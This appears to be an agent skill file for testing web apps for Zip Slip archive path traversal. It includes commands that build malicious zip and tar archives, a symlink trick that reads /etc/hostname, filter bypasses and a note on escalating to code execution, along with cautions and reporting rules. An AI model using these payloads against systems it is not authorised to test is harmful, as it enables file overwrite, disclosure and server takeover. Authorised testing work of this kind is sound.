---
name: zip-slip
description: "Zip Slip (archive extraction path traversal). Use when an app extracts an uploaded/processed archive (zip/tar/jar/war/apk/rar/7z) and may write entries outside the target dir."
metadata:
  user-invocable: "true"
---

# Zip Slip

## Shortcut
Craft an archive whose entry names contain `../` so extraction writes outside the intended directory, for example into the web folder. Start with one step up and a name nobody uses, upload it, and look for it at its web address. Never aim at a file that exists: it is overwritten.

## Detection
- One entry `../osm-q7x.txt`, then `../../`, and so on. Look for the file at its web address, or in another list of the app.
- A link instead: an entry that points to `/etc/hostname`. Open it in the app after unpacking: its content = read.

## Payloads
Malicious archive layout:
```
t.zip
 ├── ok.txt
 └── ../osm-q7x.txt
```
Build it:
```bash
python3 -c "import zipfile as z;f=z.ZipFile('t.zip','w');f.writestr('ok.txt','ok');f.writestr('../osm-q7x.txt','q7x');f.close()"
python3 -c "import tarfile as t,io;f=t.open('t.tar','w');i=t.TarInfo('../osm-q7x.txt');i.size=3;f.addfile(i,io.BytesIO(b'q7x'));f.close()"
ln -s /etc/hostname link.txt && zip --symlinks link.zip link.txt
```

## Bypasses
- `../` filtered -> try `..\\` (Windows), absolute paths, or deep `....//` depending on the extractor's normalization.
- Symlink-following extractors: ship a symlink entry pointing outside the dir.

## Escalation & Impact
- A file of yours in a folder that runs code -> commands on the server (say so in the report; do it in a lab only).

## Proof
- `osm-q7x.txt` with your text at an address outside the unpack folder, or the content of `/etc/hostname` through the link. Then ask them to delete the file, or delete it.

## Do not report
- `../osm-q7x.txt` in the app's file list: that is only the name. `unzip`, Python's `zipfile` and PHP's `ZipArchive` cut the `../` off. Python's `tarfile` before 3.14 doesn't by itself.
- An upload that is accepted, with no file found outside.

## Tools
- [evilarc](https://github.com/ptoomey3/evilarc) (Python 2), [slipit](https://github.com/usdAG/slipit), [snyk/zip-slip-vulnerability](https://github.com/snyk/zip-slip-vulnerability) (affected libs).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Zip%20Slip
- https://snyk.io/research/zip-slip-vulnerability
